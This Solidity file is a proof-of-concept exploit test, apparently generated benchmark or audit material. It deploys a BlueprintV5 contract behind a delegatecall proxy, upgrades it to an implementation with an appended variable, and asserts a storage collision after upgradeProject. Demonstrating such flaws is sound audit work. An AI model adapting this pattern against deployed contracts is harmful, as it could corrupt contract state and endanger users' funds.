// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleProxy_583_L11_r1 {
    bytes32 private constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    constructor(address impl) {
        assembly {
            sstore(IMPL_SLOT, impl)
        }
    }

    fallback() external payable {
        assembly {
            let impl := sload(IMPL_SLOT)
            calldatacopy(0, 0, calldatasize())
            let result := delegatecall(gas(), impl, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch result
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }

    receive() external payable {}
}

contract BlueprintV5Appended_583_L11_r1 is BlueprintV5 {
    uint256 public newVariable;
}

contract Exploit_583_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(address(this));

        BlueprintV5 impl = new BlueprintV5();
        SimpleProxy_583_L11_r1 proxy = new SimpleProxy_583_L11_r1(address(impl));
        _protocol(address(proxy));

        BlueprintV5(address(proxy)).initialize();

        bytes32 pid = keccak256("pid");
        address user = address(0xBEEF);
        vm.prank(user);
        BlueprintV5(address(proxy)).createProjectIDAndProposalRequest(pid, "rec", "url");

        BlueprintV5Appended_583_L11_r1 newImpl = new BlueprintV5Appended_583_L11_r1();
        BlueprintV5(address(proxy)).upgradeToAndCall(address(newImpl), "");

        vm.prank(user);
        BlueprintV5(address(proxy)).upgradeProject(pid);

        uint256 newVar = BlueprintV5Appended_583_L11_r1(address(proxy)).newVariable();
        assertTrue(newVar != 0, "no storage collision");
    }
}
